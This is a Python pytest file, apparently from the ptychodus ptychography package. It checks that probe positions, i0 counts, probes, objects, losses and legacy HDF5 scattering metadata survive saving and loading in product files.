def test_i0_round_trip(tmp_path: Path, file_io: Any, suffix: str) -> None:
    product = _make_product(num_positions=4, with_i0=True)

    loaded = _round_trip_product(file_io, tmp_path / f'product{suffix}', product)
    counts = loaded.probe_positions.get_i0()

    expected = product.probe_positions.get_i0()

    assert counts is not None
    assert expected is not None
    numpy.testing.assert_allclose(counts, expected)


@pytest.mark.parametrize(('file_io', 'suffix'), PRODUCT_FILE_IO)
def test_absent_i0_stays_absent(tmp_path: Path, file_io: Any, suffix: str) -> None:
    """Unmeasured counts must come back as None, not as a column of zeros."""
    product = _make_product(with_i0=False)

    loaded = _round_trip_product(file_io, tmp_path / f'product{suffix}', product)

    assert loaded.probe_positions.get_i0() is None

    for point in loaded.probe_positions:
        assert point.i0 is None


@pytest.mark.parametrize(('file_io', 'suffix'), PRODUCT_FILE_IO)
def test_probe_positions_round_trip(tmp_path: Path, file_io: Any, suffix: str) -> None:
    product = _make_product(num_positions=4)

    loaded = _round_trip_product(file_io, tmp_path / f'product{suffix}', product)

    numpy.testing.assert_array_equal(
        loaded.probe_positions.get_indexes(), product.probe_positions.get_indexes()
    )
    numpy.testing.assert_allclose(
        loaded.probe_positions.get_coordinates_x_m(),
        product.probe_positions.get_coordinates_x_m(),
    )
    numpy.testing.assert_allclose(
        loaded.probe_positions.get_coordinates_y_m(),
        product.probe_positions.get_coordinates_y_m(),
    )


@pytest.mark.parametrize(('file_io', 'suffix'), PRODUCT_FILE_IO)
def test_probe_round_trips(tmp_path: Path, file_io: Any, suffix: str) -> None:
    product = _make_product(with_opr=True)

    loaded = _round_trip_product(file_io, tmp_path / f'product{suffix}', product)

    numpy.testing.assert_allclose(loaded.probes.get_array(), product.probes.get_array())
    assert loaded.probes.num_coherent_modes == product.probes.num_coherent_modes
    assert loaded.probes.num_incoherent_modes == product.probes.num_incoherent_modes

    # Compared against the source, not a literal: a writer that stores the object's pixel
    # size for the probe would satisfy a hardcoded assertion whenever the two agree.
    expected_geometry = product.probes.get_pixel_geometry()
    loaded_geometry = loaded.probes.get_pixel_geometry()
    assert loaded_geometry.width_m == pytest.approx(expected_geometry.width_m)
    assert loaded_geometry.height_m == pytest.approx(expected_geometry.height_m)

    numpy.testing.assert_allclose(loaded.probes.get_opr_weights(), product.probes.get_opr_weights())


@pytest.mark.parametrize(('file_io', 'suffix'), PRODUCT_FILE_IO)
def test_absent_opr_weights_stay_absent(tmp_path: Path, file_io: Any, suffix: str) -> None:
    product = _make_product(with_opr=False)

    loaded = _round_trip_product(file_io, tmp_path / f'product{suffix}', product)

    assert loaded.probes.get_opr_weights_or_none() is None


@pytest.mark.parametrize(('file_io', 'suffix'), PRODUCT_FILE_IO)
def test_object_round_trips(tmp_path: Path, file_io: Any, suffix: str) -> None:
    product = _make_product(with_layer_spacing=True)

    loaded = _round_trip_product(file_io, tmp_path / f'product{suffix}', product)

    numpy.testing.assert_allclose(loaded.object_.get_array(), product.object_.get_array())
    assert loaded.object_.num_layers == product.object_.num_layers
    numpy.testing.assert_allclose(loaded.object_.layer_spacing_m, product.object_.layer_spacing_m)

    expected_geometry = product.object_.get_geometry()
    loaded_geometry = loaded.object_.get_geometry()
    assert loaded_geometry.pixel_width_m == pytest.approx(expected_geometry.pixel_width_m)
    assert loaded_geometry.pixel_height_m == pytest.approx(expected_geometry.pixel_height_m)
    assert loaded_geometry.center_x_m == pytest.approx(expected_geometry.center_x_m)
    assert loaded_geometry.center_y_m == pytest.approx(expected_geometry.center_y_m)


@pytest.mark.parametrize(('file_io', 'suffix'), PRODUCT_FILE_IO)
def test_losses_round_trip(tmp_path: Path, file_io: Any, suffix: str) -> None:
    product = _make_product(with_losses=True)

    loaded = _round_trip_product(file_io, tmp_path / f'product{suffix}', product)

    assert [loss.epoch for loss in loaded.losses] == [loss.epoch for loss in product.losses]
    assert [loss.value for loss in loaded.losses] == pytest.approx(
        [loss.value for loss in product.losses]
    )


@pytest.mark.parametrize(('file_io', 'suffix'), PRODUCT_FILE_IO)
def test_no_losses_round_trips_empty(tmp_path: Path, file_io: Any, suffix: str) -> None:
    product = _make_product(with_losses=False)

    loaded = _round_trip_product(file_io, tmp_path / f'product{suffix}', product)

    assert list(loaded.losses) == []


def test_hdf5_product_without_scattering_keys_reads_as_forward(tmp_path: Path) -> None:
    """A product.h5 written before the geometry existed is a transmission product."""
    import h5py

    from ptychodus.api.io import ProductFileKeys, load_product, save_product

    file = tmp_path / 'legacy.h5'
    save_product(file, _make_product(metadata=ProductMetadata(**DISTINCTIVE_METADATA)))

    with h5py.File(file, 'r+') as h5_file:
        for key in (
            ProductFileKeys.TWO_THETA,
            ProductFileKeys.DETECTOR_GAMMA,
            ProductFileKeys.INCIDENCE_ANGLE,
        ):
            del h5_file.attrs[key]

    assert load_product(file).metadata.scattering_geometry == ScatteringGeometry()
